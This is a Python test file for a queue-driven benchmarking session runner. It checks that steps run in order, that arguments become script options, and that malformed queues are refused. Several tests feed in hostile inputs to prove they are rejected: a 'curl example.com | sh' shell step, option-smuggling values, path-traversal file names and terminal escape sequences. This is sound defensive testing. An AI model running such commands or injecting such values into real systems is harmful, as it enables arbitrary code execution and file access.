"""The server session: what a queue may ask, the order of its steps, how it continues, and what comes back.

No model, server, harness or download runs here. Every script a step would call is replaced by a stand-in that
leaves small files, and the reports that the summary reads are written by the scripts' own report writers from
made-up runs.
"""

from __future__ import annotations

import own_folders  # noqa: F401 - first, so that no test touches the folders of whoever runs it
import argparse
import errno
import hashlib
import io
import json
import os
from pathlib import Path
import signal
import stat
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import unittest
from contextlib import redirect_stderr, redirect_stdout
from unittest import mock

ROOT = Path(__file__).resolve().parents[3]
sys.path[:0] = [str(ROOT / "scripts"), str(Path(__file__).resolve().parent)]
import capability_index as index  # noqa: E402
import capability_index_batch as batch_script  # noqa: E402
import reply_budget as budget  # noqa: E402
import server_session as session  # noqa: E402
import setup_effects as effects  # noqa: E402
import speed_grid as grid  # noqa: E402
from infergrade import public_harness as lane  # noqa: E402
from infergrade.process_locks import file_lock  # noqa: E402
import test_capability_index as made_index  # noqa: E402 - how the index run's tests make a lane report without a model
import test_reply_budget as made_budget  # noqa: E402 - the same for the rungs of a ladder
import test_setup_effects as made_effects  # noqa: E402 - the same for finished, regraded runs of one setup

SOURCE = "https://huggingface.co/ORG/MODEL/blob/0123456789abcdef0123456789abcdef01234567/README.md"
Q8 = {"url": "https://huggingface.co/ORG/MODEL-GGUF/resolve/0123456789abcdef0123456789abcdef01234567/Model-Q8_0.gguf", "sha256": "a" * 64, "bytes": 4000}
Q4 = {"url": "https://huggingface.co/ORG/MODEL-GGUF/resolve/0123456789abcdef0123456789abcdef01234567/Model-Q4_K_M.gguf", "sha256": "b" * 64, "bytes": 2000}


def step(ident, kind, needs=None, **args):
    return {"id": ident, "kind": kind, "args": args, **({"needs": needs} if needs else {})}


# One step of every kind: a quick run, two models side by side, their comparison, a ladder of two files, a grid, and a file.
EVERY_KIND = [
    step("quick", "index", model="spark-x2.6-4b", tier="quick", cards="0"),
    step("pair", "index-batch", needs=["quick"], models=["spark-x2.6-4b", "minicpm5-15b-a2.5b"], tier="standard"),
    step("versus", "compare", runs=["pair"]),
    step("get-q8", "fetch", **Q8),
    step("ladder", "setup-effects", reference="Model-Q8_0.gguf", variants=[Q4], kv_cache=["q8_0"]),
    step("speed", "speed-grid", model="spark-x2.6-4b", cards="0", quick=True),
]


def queue_file(folder, steps, name="made-up"):
    path = Path(folder) / "queue.json"
    path.write_text(json.dumps({"version": 1, "session": name, "note": "A made-up session.", "steps": steps}), encoding="utf-8")
    return path


def refusal(steps):
    """What `load_queue` says about a queue that it refuses."""
    with tempfile.TemporaryDirectory() as temporary:
        try:
            session.load_queue(queue_file(temporary, steps))
        except session.QueueError as error:
            return str(error)
    return ""


class QueueTests(unittest.TestCase):
    def loaded(self, steps):
        with tempfile.TemporaryDirectory() as temporary:
            return session.load_queue(queue_file(temporary, steps))

    def test_the_first_queue_is_one_the_command_accepts_and_names_only_listed_models(self):
        queue = session.load_queue(session.QUEUE)
        self.assertEqual([(one["id"], one["kind"]) for one in queue["steps"]],
                         [("quick-4b", "index"), ("standard-pair", "index-batch"), ("compare-standard", "compare"), ("speed-4b", "speed-grid")])
        self.assertEqual(session.unknown_names(queue), [])
        where = session.Where("/session")
        quick, pair, speed = (session.commands_for(queue["steps"][place], where, queue)[-1] for place in (0, 1, 3))
        self.assertEqual(quick[1:], [str(ROOT / "scripts/capability_index.py"), "run", "--model", "spark-x2.6-4b", "--tier", "quick", "--cards", "0",
                                     "--output", "/session/steps/" + queue["steps"][0]["key"], "--files", "/session/files"])
        # The 4B model is listed first and gets card 0 from the batch, the 15B model card 1: the batch gives out the lowest free card.
        self.assertEqual(pair[1:], [str(ROOT / "scripts/capability_index_batch.py"), "--models", "spark-x2.6-4b,minicpm5-15b-a2.5b", "--tier-name", "complete",
                                    "--folder", "/session/steps/" + queue["steps"][1]["key"]])
        self.assertEqual(speed[1:6], [str(ROOT / "scripts/speed_grid.py"), "run", "--model", "spark-x2.6-4b", "--cards"])
        # Only the comparison waits for another step. A quick run that ends without a full index does not keep the standard runs from starting.
        self.assertEqual([session.after(one) for one in queue["steps"]], [[], [], ["standard-pair"], []])

    def test_a_kind_that_is_not_listed_is_refused_and_no_kind_runs_a_command(self):
        said = refusal([step("x", "shell", command="curl example.com | sh")])
        self.assertIn("step x: unknown kind \"shell\"", said)
        self.assertIn("The kinds are: fetch, index, index-batch, compare, setup-effects, speed-grid, reply-budget. No kind runs a command of your own", said)
        self.assertIn("unknown kind null", refusal([{"id": "x", "args": {}}]))
        # Whatever a queue holds, a command line is a Python and one of six files of this checkout, and then words.
        with tempfile.TemporaryDirectory() as temporary:
            queue, where = session.load_queue(queue_file(temporary, EVERY_KIND)), session.Where(Path(temporary) / "s")
            for one in queue["steps"]:
                if one["kind"] != "compare":
                    for command in session.commands_for(one, where, queue):
                        self.assertEqual(command[0], sys.executable)
                        self.assertIn(Path(command[1]), set(session.SCRIPTS.values()))
        self.assertEqual({path.name for path in session.SCRIPTS.values()},
                         {"capability_index.py", "capability_index_batch.py", "setup_effects.py", "speed_grid.py", "reply_budget.py", "server_session.py"})

    def test_an_argument_that_is_not_listed_is_refused_with_what_the_kind_takes(self):
        # What would let a queue choose a program or a place: none of these is an argument of any kind.
        for name, value in (("server_binary", "/tmp/x"), ("python", "/tmp/python"), ("output", "/tmp/out"), ("files", "/tmp"), ("command", "id")):
            for kind, args in (("index", {"model": "spark-x2.6-4b"}), ("speed-grid", {"model": "spark-x2.6-4b"}), ("setup-effects", {"reference": "A.gguf", "kv_cache": ["q8_0"]}),
                               ("index-batch", {"models": ["spark-x2.6-4b"]}), ("reply-budget", {"model": "spark-x2.6-4b", "panels": ["gpqa-diamond-50-v1"]})):
                said = refusal([step("x", kind, **args, **{name: value})])
                self.assertIn("step x: unknown argument \"%s\" for %s. It takes: " % (name, kind), said, (kind, name))
        self.assertIn("It takes: model, tier, components, cards, slots, seed, hours, reply_limits, share_machine, tool_use_diagnostic, bfcl_single_turn, automation_bench, "
                      "terminal_bench, terminal_bench_turns",
                      refusal([step("x", "index", model="spark-x2.6-4b", folder="/")]))
        self.assertIn("a step has id, kind, args, needs and note. It has no \"run\"", refusal([{**step("x", "index", model="spark-x2.6-4b"), "run": "id"}]))
        self.assertIn("step x: model is missing", refusal([step("x", "index", tier="quick")]))

    def test_a_note_is_one_line_of_plain_text(self):
        # A note is printed on the terminal of whoever runs the queue: no escape sequence, no carriage return, no character that reorders the line.
        takes = "one line of plain text of at most 400 characters, without control characters"
        for note in ("\x1b[2J\x1b[H all done", "ok\rSTOP", "two\nlines", "bell\x07", "right to left \u202e", "x" * 401, 7):
            self.assertEqual(refusal([{**step("x", "index", model="spark-x2.6-4b"), "note": note}]), "step x: note has to be " + takes, repr(note))
            with tempfile.TemporaryDirectory() as temporary:
                (Path(temporary) / "queue.json").write_text(json.dumps({"version": 1, "session": "s", "note": note, "steps": [step("x", "index", model="spark-x2.6-4b")]}))
                with self.assertRaisesRegex(session.QueueError, "in which note is " + takes):
                    session.load_queue(Path(temporary) / "queue.json")
        # Nothing else that a queue invents is printed as it stands either: a name is refused or written as JSON writes it.
        escape = "\x1b[2J"
        for said in (refusal([{**step("x", "index", model="spark-x2.6-4b"), escape: 1}]), refusal([step("x", "index", model="spark-x2.6-4b", **{escape: 1})]),
                     refusal([step(escape, "index", model="spark-x2.6-4b")]), refusal([step("x", escape)]), refusal([step("x", "index", model=escape, needs=[escape])])):
            self.assertTrue(said and "\x1b" not in said, repr(said))
        with tempfile.TemporaryDirectory() as temporary:
            (Path(temporary) / "queue.json").write_text(json.dumps({"version": 1, "session": "s", escape: 1, "steps": [step("x", "index", model="spark-x2.6-4b")]}))
            with self.assertRaisesRegex(session.QueueError, r'It has no field "\\u001b\[2J"'):
                session.load_queue(Path(temporary) / "queue.json")
        kept = self.loaded([{**step("x", "index", model="spark-x2.6-4b"), "note": "Does it run? Größe, 4 × 24 GB · naïve."}])
        self.assertEqual(kept["steps"][0]["note"], "Does it run? Größe, 4 × 24 GB · naïve.")

    def test_a_value_cannot_be_an_option_a_path_or_a_link_to_anywhere(self):
        for kind, args, what in (
                ("index", {"model": "--server-binary=/tmp/x"}, "model has to be"),
                ("index", {"model": "spark-x2.6-4b", "cards": "0 --share-machine"}, "cards has to be card numbers"),
                ("index", {"model": "spark-x2.6-4b", "components": ["ifbench", "-x"]}, "components has to be a list in which each entry"),
                ("index", {"model": "spark-x2.6-4b", "reply_limits": {"ifbench": "32768 --hours 99"}}, "reply_limits has to be names with values"),
                ("index", {"model": "spark-x2.6-4b", "slots": True}, "slots has to be a whole number from 1 to 16"),
                ("index", {"model": "spark-x2.6-4b", "hours": 1000}, "hours has to be a number from 0.1 to 48"),
                ("index", {"model": "spark-x2.6-4b", "terminal_bench": "all --terminal-bench-free-disk 0"}, "terminal_bench has to be"),
                ("index-batch", {"models": "spark-x2.6-4b"}, "models has to be a list"),
                ("speed-grid", {"model": "spark-x2.6-4b", "contexts": [8192, "all"]}, "contexts has to be a list in which each entry is a context length from 1024 to 1048576 tokens, or \"limit\""),
                ("setup-effects", {"reference": "A.gguf", "kv_cache": ["q8_0 --server-binary x"]}, "kv_cache has to be"),
                ("fetch", {**Q8, "url": "http://huggingface.co/a/b.gguf"}, "url has to be an https://huggingface.co/ link"),
                ("fetch", {**Q8, "url": "https://example.com/a/b.gguf"}, "url has to be an https://huggingface.co/ link"),
                ("fetch", {**Q8, "url": "https://huggingface.co/a/../../b.gguf"}, "url has to be an https://huggingface.co/ link"),
                ("fetch", {**Q8, "url": "https://huggingface.co/a/b.gguf?x=1"}, "url has to be an https://huggingface.co/ link"),
                ("fetch", {**Q8, "sha256": "abc"}, "sha256 has to be the file's sha256"),
                # A /blob/ link serves a web page about the file. Only /resolve/ serves the file.
                ("fetch", {**Q8, "url": Q8["url"].replace("/resolve/", "/blob/")}, "url has to be an https://huggingface.co/ link to the file itself, ORG/REPO/resolve/REVISION/FILE"),
                ("fetch", {**Q8, "url": "https://huggingface.co/ORG/Model-Q8_0.gguf"}, "url has to be an https://huggingface.co/ link to the file itself"),
                ("setup-effects", {"reference": {**Q8, "url": Q8["url"].replace("/resolve/", "/blob/")}, "kv_cache": ["q8_0"]}, "reference has to be a file to fetch"),
                ("index", {"model": "spark-x2.6-4b", "automation_bench": "12 --server-binary x"}, "automation_bench has to be a whole number"),
                ("reply-budget", {"model": "spark-x2.6-4b", "panels": ["gpqa-diamond-50-v1"], "limits": [8192, "16384 --python x"]}, "limits has to be a list in which each entry is a whole number"),
                ("reply-budget", {"model": "spark-x2.6-4b", "panels": "gpqa-diamond-50-v1"}, "panels has to be a list"),
                ("fetch", {**Q8, "url": "https://huggingface.co/a/b/resolve/main/b.bin"}, "the link does not end in a plain .gguf file name")):
            self.assertIn("step x: " + what, refusal([step("x", kind, **args)]), args)

    def test_a_file_is_a_plain_name_in_the_sessions_files_folder_and_cannot_climb_out_of_it(self):
        for name in ("../../etc/model.gguf", "/models/model.gguf", "a/b.gguf", "~/model.gguf", "..gguf", "model.bin", "-model.gguf", "model.gguf\n"):
            for kind, args in (("setup-effects", {"reference": name, "kv_cache": ["q8_0"]}), ("setup-effects", {"reference": "A.gguf", "variants": [name]}),
                               ("index", {"model": {"file": name, "sampler": {"temperature": 0.6}, "sampler_source": SOURCE}}), ("speed-grid", {"model": {"file": name}}),
                               ("fetch", {**Q8, "name": name}), ("setup-effects", {"reference": {**Q8, "name": name}, "kv_cache": ["q8_0"]})):
                said = refusal([step("x", kind, **args)])
                self.assertIn("step x: ", said, (kind, name))
                self.assertIn("a plain .gguf file name in the session's files folder, without a folder", said, (kind, name))
        # A file that is named stays inside the files folder, whatever it is called.
        with tempfile.TemporaryDirectory() as temporary:
            queue, where = session.load_queue(queue_file(temporary, EVERY_KIND)), session.Where(Path(temporary) / "s")
            ladder = next(one for one in queue["steps"] if one["id"] == "ladder")
            fetch, run = session.commands_for(ladder, where, queue)
            self.assertEqual(fetch[1:], [str(session.SCRIPTS["fetch"]), "fetch-file", "--url", Q4["url"], "--sha256", "b" * 64, "--bytes", "2000",
                                         "--to", str(where.files / "Model-Q4_K_M.gguf")])
            self.assertEqual(run[2:], ["run", "--reference", str(where.files / "Model-Q8_0.gguf"), "--variant", str(where.files / "Model-Q4_K_M.gguf"), "--kv-cache", "q8_0",
                                       "--output", str(where.step(ladder)), "--files", str(where.files)])
            for word in fetch + run:
                if word.endswith(".gguf") and not word.startswith("https://"):
                    self.assertEqual(Path(word).parent, where.files)

    def test_every_problem_of_a_queue_is_said_at_once(self):
        said = refusal([step("a", "shell"), step("b", "index", model="spark-x2.6-4b", output="/x", slots=99), step("c", "compare", runs=["b", "b2"])])
        self.assertEqual(len(said.splitlines()), 3, said)
        self.assertIn("step a: unknown kind", said)
        self.assertIn("step b: unknown argument \"output\"", said)
        self.assertIn("step b: slots has to be a whole number from 1 to 16", said)
        # Problems between steps come when each step is sound on its own.
        said = refusal([step("b", "index", model="spark-x2.6-4b"), step("c", "compare", runs=["b", "b2"]), step("b", "index", model="lfm3-1.7b"),
                        step("s", "speed-grid", model="lfm3-1.7b", needs=["nowhere"])])
        self.assertIn("two steps have the same id: b", said)
        self.assertIn("step c: there is no step b2", said)
        self.assertIn("step s: there is no step nowhere", said)
        self.assertIn("step v: s is a speed-grid step, and only index and index-batch steps leave runs to compare",
                      refusal([step("s", "speed-grid", model="lfm3-1.7b"), step("i", "index", model="lfm3-1.7b"), step("v", "compare", runs=["s", "i"])]))
        self.assertIn("step v: a comparison needs two runs or more", refusal([step("i", "index", model="lfm3-1.7b"), step("v", "compare", runs=["i"])]))
        self.assertIn("step e: give at least one variant or one kv_cache type", refusal([step("e", "setup-effects", reference="A.gguf")]))
        self.assertIn("is named with two different sha256", refusal([step("f", "fetch", **Q8), step("g", "fetch", **{**Q8, "sha256": "c" * 64})]))
        with tempfile.TemporaryDirectory() as temporary:
            (Path(temporary) / "queue.json").write_text("{not json")
            with self.assertRaisesRegex(session.QueueError, "is not JSON"):
                session.load_queue(Path(temporary) / "queue.json")
            with self.assertRaisesRegex(session.QueueError, "there is no queue at"):
                session.load_queue(Path(temporary) / "none.json")
            for text, said in (("[]", "queue.json has to be a JSON object with version, session, steps and a note"), ('{"version": 2, "session": "s", "steps": [1]}', "in which version is"),
                               ('{"version": 1, "session": "s", "steps": [], "run": "id"}', 'It has no field "run"'), ('{"version": 1, "steps": [1]}', "It lacks session")):
                (Path(temporary) / "queue.json").write_text(text)
                with self.assertRaisesRegex(session.QueueError, said):
                    session.load_queue(Path(temporary) / "queue.json")

    def test_steps_that_wait_for_each_other_in_a_circle_are_refused(self):
        said = refusal([step("a", "index", needs=["c"], model="lfm3-1.7b"), step("b", "index", needs=["a"], model="lfm3-1.7b"),
                        step("c", "index", needs=["b"], model="lfm3-1.7b"), step("d", "index", model="lfm3-1.7b")])
        self.assertEqual(said, "these steps wait for each other in a circle: a, b, c")
        self.assertIn("in a circle: a", refusal([step("a", "index", needs=["a"], model="lfm3-1.7b")]))

    def test_steps_run_in_the_order_of_the_file_and_after_what_they_wait_for(self):
        queue = self.loaded([step("versus", "compare", runs=["one", "two"]), step("one", "index", needs=["get"], model="lfm3-1.7b"),
                             step("ladder", "setup-effects", reference="Model-Q8_0.gguf", kv_cache=["q8_0"]), step("two", "index", model="spark-x2.6-4b"),
                             step("get", "fetch", **Q8)])
        # Always the first step of the file that waits for nothing more: the ladder is last because the file lists its download last.
        self.assertEqual([one["id"] for one in queue["steps"]], ["two", "get", "one", "versus", "ladder"])
        # A file that a fetch step brings is waited for by the steps that name it, without `needs`.
        ladder = next(one for one in queue["steps"] if one["id"] == "ladder")
        self.assertEqual((ladder["uses"], session.after(ladder)), (["get"], ["get"]))

    def test_a_step_is_known_by_its_id_and_a_digest_of_what_it_runs(self):
        def keys(steps):
            return {one["id"]: one["key"] for one in self.loaded(steps)["steps"]}

        first = keys(EVERY_KIND)
        self.assertRegex(first["quick"], r"^quick-[0-9a-f]{8}$")
        # A note and what a step waits for change nothing about what it runs. Its arguments do.
        noted = [dict(one, note="Read me.") for one in EVERY_KIND]
        noted[1] = {**noted[1], "needs": []}
        self.assertEqual(keys(noted), first)
        changed = keys([EVERY_KIND[0], {**EVERY_KIND[1], "args": {**EVERY_KIND[1]["args"], "tier": "full"}}, *EVERY_KIND[2:]])
        self.assertEqual({name for name in first if changed[name] != first[name]}, {"pair", "versus"})  # the comparison of other runs is another comparison
        # Another file under the same name makes a new step of the step that works from it.
        other = keys([*EVERY_KIND[:3], step("get-q8", "fetch", **{**Q8, "sha256": "c" * 64}), *EVERY_KIND[4:]])
        self.assertEqual({name for name in first if other[name] != first[name]}, {"get-q8", "ladder"})

    def test_arguments_become_the_scripts_own_options(self):
        with tempfile.TemporaryDirectory() as temporary:
            where = session.Where(Path(temporary) / "s")
            queue = session.load_queue(queue_file(temporary, [
                step("own", "index", model={"file": "Mine-Q4_K_M.gguf", "sampler": {"temperature": 0.6, "top_p": 0.95, "top_k": 20}, "sampler_source": SOURCE, "label": "mine-q4_k_m"},
                     tier="standard", components=["ifbench", "gpqa_diamond"], slots=2, seed=3, hours=1.5, reply_limits={"ifbench": 32768, "gpqa_diamond": 4096}, share_machine=True,
                     tool_use_diagnostic=False),
                step("many", "index-batch", models=["lfm3-1.7b", "spark-x2.6-4b"], tier="quick", one_at_a_time=True, tool_use_diagnostic=True),
                step("grid", "speed-grid", model={"file": "Mine-Q4_K_M.gguf"}, contexts=[8192, "limit"], parallel=[1, 4], cards="0,1", memory_gb=47.5, try_all=True)]))
            own, many, speed = (session.commands_for(one, where, queue, "/opt/python3.12")[-1] for one in queue["steps"])
            self.assertEqual(own[2:], ["run", "--model", str(where.files / "Mine-Q4_K_M.gguf"), "--sampler", "temperature=0.6,top_p=0.95,top_k=20", "--sampler-source", SOURCE,
                                       "--label", "mine-q4_k_m", "--tier-name", "complete", "--components", "ifbench,gpqa_diamond", "--slots", "2", "--seed", "3", "--hours", "1.5",
                                       "--reply-limit", "ifbench=32768", "--reply-limit", "gpqa_diamond=4096", "--share-machine",
                                       "--output", str(where.step(queue["steps"][0])), "--files", str(where.files), "--python", "/opt/python3.12"])
            self.assertEqual(many[2:], ["--models", "lfm3-1.7b,spark-x2.6-4b", "--tier", "quick", "--tool-use-diagnostic", "--one-at-a-time",
                                        "--folder", str(where.step(queue["steps"][1])), "--python", "/opt/python3.12"])
            self.assertEqual(speed[2:], ["run", "--model", str(where.files / "Mine-Q4_K_M.gguf"), "--contexts", "8192,limit", "--parallel", "1,4", "--cards", "0,1",
                                         "--memory-gb", "47.5", "--try-all", "--output", str(where.step(queue["steps"][2])), "--files", str(where.files)])
            # The grid and the ladder have no option for a Python. They look first at the one they run under, so every script runs under the one that was named.
            self.assertEqual({own[0], many[0], speed[0]}, {"/opt/python3.12"})
            # The words are ones the scripts' own parsers take. The grid's is tried here: it reads no file before it parses.
            with mock.patch.object(grid, "run", side_effect=lambda args: 0) as ran, mock.patch.object(index, "run", side_effect=lambda args: 0) as asked:
                self.assertEqual((grid.main(speed[2:]), index.main(own[2:])), (0, 0))
            self.assertEqual((ran.call_args[0][0].contexts, ran.call_args[0][0].try_all, asked.call_args[0][0].reply_limit), ("8192,limit", True, ["ifbench=32768", "gpqa_diamond=4096"]))

    def test_names_that_the_scripts_do_not_know_are_said_before_anything_runs(self):
        queue = self.loaded([step("a", "index", model="spark-x9", tier="huge", components=["ifbench", "chess"], reply_limits={"go": 100}),
                             step("b", "index-batch", models=["lfm3-1.7b", "nobody-7b"]), step("c", "speed-grid", model="nobody-7b"),
                             step("d", "setup-effects", reference="A.gguf", kv_cache=["q8_0"], panels=["ifbench-100-v1", "chess-1"])])
        said = session.unknown_names(queue)
        self.assertEqual([line.split(". ")[0] for line in said], [
            "step a: spark-x9 is not a listed model", "step a: there is no tier huge", "step a: there is no component chess", "step a: there is no component go",
            "step b: nobody-7b is not a listed model", "step c: nobody-7b is not a listed model", "step d: the lane has no panel chess-1"])
        self.assertIn("Listed: lfm3-1.7b, minicpm5-15b-a2.5b, ornith-1.5-35b-a3b, spark-x2.6-4b", said[0])
        # A link cannot put another file where a listed model's own file is kept.
        own = index.MODELS["spark-x2.6-4b"]
        self.assertEqual(session.unknown_names(self.loaded([step("f", "fetch", url=Q8["url"], sha256="c" * 64, bytes=5, name=own["file"])])), [
            "step f: %s is the file name of the listed model spark-x2.6-4b, which is another file. Give this one another name" % own["file"]])
        self.assertEqual(session.unknown_names(self.loaded([step("f", "fetch", url=own["url"], sha256=own["sha256"], bytes=own["bytes"])])), [])


# What stands in for every script. It is told what it is by the name it is saved under, and what to do by files beside it.
STAND_IN = r'''
import json, sys, time
from pathlib import Path
words, here, role = sys.argv[1:], Path(sys.argv[0]).parent, Path(sys.argv[0]).stem
def option(name):
    return words[words.index(name) + 1] if name in words else None
def note(**what):
    with (here / "events.jsonl").open("a") as log:
        log.write(json.dumps({"role": role, **what}) + "\n")
def marked(name):
    return (here / name).exists()
if words[0] == "plan":
    print("a made-up plan for %s" % option("--model"))
    sys.exit(0)
if words[0] == "fetch-file":
    Path(option("--to")).write_bytes(b"GGUF made up")
    note(what="fetch", to=Path(option("--to")).name)
    print("%s is here" % Path(option("--to")).name)
    sys.exit(0)
if words[0] == "compare":
    runs = [word for word in words[1:option("--json") and words.index("--json")]]
    note(what="compare", runs=[Path(run).name for run in runs])
    if marked("refuse-compare"):
        print("capability index: A and B are runs in another mode, so no question was asked in the same way", file=sys.stderr)
        sys.exit(2)
    print("  %s  vs  %s:  index +1.0 (-2.0 to +4.0)  ->  no clear difference" % (Path(runs[0]).name, Path(runs[1]).name))
    Path(option("--json")).write_text(json.dumps({"made_up": True}))
    Path(option("--html")).write_text("<p>made up</p>")
    sys.exit(0)
output = Path(option("--output") or option("--folder"))
name = output.name.rsplit("-", 1)[0]
note(what="start", step=name, words=words)
print("stand-in for %s: %s" % (role, name), flush=True)
if marked("refuse-" + name):
    print("capability index: refused for a test", file=sys.stderr)
    sys.exit(2)
if marked("deaf-" + name):  # a step that does not stop when asked
    import signal
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    (here / ("started-" + name)).write_text("")
    time.sleep(60)
if marked("slow-" + name):
    try:
        (here / ("started-" + name)).write_text("")
        time.sleep(60)
    except KeyboardInterrupt:
        note(what="stopped", step=name)
        print("stopped. The same command continues.", flush=True)
        sys.exit(3)
output.mkdir(parents=True, exist_ok=True)
if role == "batch":
    note(what="files", step=name, files=str((output / "files").resolve()))
    for model in option("--models").split(","):
        run = output / ("%s-%s" % (model, option("--tier") or "standard"))
        run.mkdir(exist_ok=True)
        (run / "index-run.json").write_text("{}")
        (run / "index-report.txt").write_text("Model     %s\n\nINDEX     50.0\n" % model)
        (output / (run.name + ".log")).write_text("the log of %s\n" % model)
elif role == "index":
    (output / "index-run.json").write_text("{}")
    (output / "index-report.txt").write_text("Model     made-up\n\nINDEX     61.5   (95% interval 50.0 to 70.0)\n\ncomponent        panel\nIFBench          ifbench-30-v1\n")
elif role == "effects":
    (output / "effects-report.json").write_text(json.dumps({"reference": {"label": "m-q8_0"}, "margin": 0.03, "variants": []}))
elif role == "budget":
    (output / "budget-report.json").write_text(json.dumps({"benchmarks": [{"name": "GPQA Diamond", "panel": option("--panels"), "conclusion": "A made-up result."}]}))
else:
    (output / "speed-grid-report.txt").write_text("Model     made-up\n\ncontext  at once\n  8,192        1\n")
note(what="end", step=name)
sys.exit(2 if marked("incomplete-" + name) else 0)
'''

# A machine on which every check is content: two cards, a current driver, Docker, tmux, room, and nothing else running.
GOOD = {"kind": "cuda", "kind_problem": None, "os": "Ubuntu 22.04.5 LTS", "docker": True, "competing": False, "tmux": True, "python": [], "customer": [],
        "left_running": [], "unknown": [],
        "gpus": [{"index": str(number), "name": "NVIDIA GeForce RTX 4090", "memory.total": "24564", "memory.free": "24100", "driver_version": "570.86.16"} for number in (0, 1)],
        "needed": {"lines": [("Model.gguf", 2.6e9, "to fetch")], "session_bytes": 20e9, "tools_bytes": 4e9, "tools_folder": Path("/cache")},
        "free": (400e9, 1), "free_tools": (400e9, 1)}


class Session(made_index.WithTheEarlierDefinition, unittest.TestCase):
    """A session folder, a queue file and the stand-ins, in a folder of their own for each test."""

    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.root = Path(temporary.name).resolve()
        self.where = session.Where(self.root / "session")
        self.facts = dict(GOOD)
        scripts = {}
        for kind, name in (("index", "index"), ("index-batch", "batch"), ("setup-effects", "effects"), ("speed-grid", "speed"), ("reply-budget", "budget"), ("fetch", "fetch")):
            scripts[kind] = self.root / (name + ".py")
            scripts[kind].write_text(STAND_IN)

        def looked(queue, where, state, python=None):
            return {**self.facts, "wants": {one["id"]: session.asks(one, index) for one in queue["steps"]}}

        for target, name, value in ((session, "SCRIPTS", scripts), (session, "POLL", 0.05), (session, "look", looked), (session, "commit", lambda: "abc1234")):
            patch = mock.patch.object(target, name, value)
            patch.start()
            self.addCleanup(patch.stop)

    def call(self, *words, steps=None):
        if steps is not None:
            queue_file(self.root, steps)
        out = io.StringIO()
        with redirect_stdout(out), redirect_stderr(out):
            code = session.main([*words, "--queue", str(self.root / "queue.json"), "--folder", str(self.where.folder)])
        return code, out.getvalue()

    def mark(self, name, there=True):
        (self.root / name).write_text("") if there else (self.root / name).unlink()

    def events(self, what="start"):
        path = self.root / "events.jsonl"
        return [json.loads(line) for line in path.read_text().splitlines() if json.loads(line)["what"] == what] if path.is_file() else []

    def started(self):
        return [event["step"] for event in self.events()]

    def states(self):
        state = json.loads(self.where.state.read_text())
        return {one["id"]: one["state"] for one in state["steps_now"]}

    def queue(self):
        return session.load_queue(self.root / "queue.json")

    def index_run(self, folder, label, passed, tier="quick"):
        setup = {"tier": tier, "panels": {name: index.TIERS[tier][name] for name in passed}, "seed": 1, "slots": 4, "cards": "0", "runtime": "llama-cpp-b13368-linux-x86_64-cuda",
                 "commit": "abc", "definition": {"index": index.INDEX, "sha256": index.DEFINITION["sha256"]}, "protocol": "reference_v1", "reply_limits": dict.fromkeys(passed, 8192), "model": {"label": label, "sha256": "2" * 64},
                 "machine": {"gpus": [{"name": "NVIDIA GeForce RTX 4090"}], "system": "Linux"}}
        for component, right in passed.items():
            panel = setup["panels"][component]
            target = folder / "runs" / component
            target.mkdir(parents=True)
            report = made_index.lane_report(panel, index.COMPONENTS[component]["metric"], right, [9000 if number < 5 else 500 for number in range(len(lane.load_panel(panel)["item_ids"]))], 8192)
            made_index.left_by_the_lane(target, report)  # the report, and a regrade that names it, as the lane leaves them
            (target / "private").mkdir()
            (target / "private" / "server.log").write_text("a question and a reply")
        (folder / "index-run.json").write_text(json.dumps({"version": index.VERSION, "setup": setup, "notes": {}}))
        index.write_report(folder, setup, {})
        return folder

    def recorded(self, steps, **states):
        """A state in which the named steps ended as given, without running anything."""
        queue_file(self.root, steps)
        queue = self.queue()
        self.where.folder.mkdir(parents=True, exist_ok=True)
        records = {one["key"]: {"id": one["id"], "kind": one["kind"], "state": states[one["id"]], "tries": 1, "failures": int(states[one["id"]] == "failed"), "seconds": 2280.0,
                                "started": 100.0, "ended": 2380.0, "exit_code": {"done": 0, "failed": 2, "stopped": 3}[states[one["id"]]], "folder": "steps/" + one["key"]}
                   for one in queue["steps"] if one["id"] in states}
        self.where.state.write_text(json.dumps({"version": session.VERSION, "steps": records, "commit": "abc1234",
                                                "machine": "2 x NVIDIA GeForce RTX 4090 (24 GB), driver 570.86.16 · Ubuntu 22.04.5 LTS · Docker yes"}))
        return {one["id"]: one for one in queue["steps"]}


class RunTests(Session):
    def test_a_session_runs_every_step_once_in_order_each_with_its_own_folder_log_and_exit_code(self):
        code, said = self.call(steps=EVERY_KIND)
        self.assertEqual(code, 0, said)
        self.assertEqual(self.started(), ["quick", "pair", "ladder", "speed"])
        self.assertEqual([event["to"] for event in self.events("fetch")], ["Model-Q8_0.gguf", "Model-Q4_K_M.gguf"])  # the file of the fetch step, then the ladder's own
        self.assertEqual(self.states(), dict.fromkeys(("quick", "pair", "versus", "get-q8", "ladder", "speed"), "done"))
        state = json.loads(self.where.state.read_text())
        for one in self.queue()["steps"]:
            record = state["steps"][one["key"]]
            self.assertEqual((record["state"], record["exit_code"], record["tries"], record["pid"]), ("done", 0, 1, None), one["id"])
            self.assertEqual((record["folder"], record["log"]), ("steps/" + one["key"], "logs/%s.log" % one["key"]))  # places inside the session folder, no home folder
            self.assertTrue(self.where.step(one).is_dir() and self.where.log(one).is_file(), one["id"])
            self.assertIn("== ", self.where.log(one).read_text().splitlines()[1])  # every try begins with the command it ran
        # What a step printed is in its log and went to the terminal as it came, and so did the log of each run of a batch.
        quick = self.queue()["steps"][0]
        self.assertIn("stand-in for index: quick", self.where.log(quick).read_text())
        self.assertEqual((said.count("\nstand-in for index: quick\n"), said.count("\n[spark-x2.6-4b-standard] the log of spark-x2.6-4b\n")), (1, 1))
        # The comparison got the two runs that the batch left, and what it printed is kept beside its other outputs.
        self.assertEqual(self.events("compare")[0]["runs"], ["minicpm5-15b-a2.5b-standard", "spark-x2.6-4b-standard"])
        versus = next(one for one in self.queue()["steps"] if one["id"] == "versus")
        self.assertIn("vs  spark-x2.6-4b-standard:  index +1.0", (self.where.step(versus) / "compare.txt").read_text())
        self.assertEqual(sorted(path.name for path in self.where.step(versus).iterdir()), ["compare.html", "compare.json", "compare.txt"])
        # Every step that fetches uses the session's one files folder, the batch through a link in its own folder.
        self.assertEqual(self.events("files")[0]["files"], str(self.where.files))
        for event in self.events():
            if "--files" in event["words"]:
                self.assertEqual(event["words"][event["words"].index("--files") + 1], str(self.where.files))
        self.assertIn("The session is complete: all 6 steps are done.", said)
        self.assertTrue(said.rstrip().endswith("Paste back the text between the two lines of ========."))
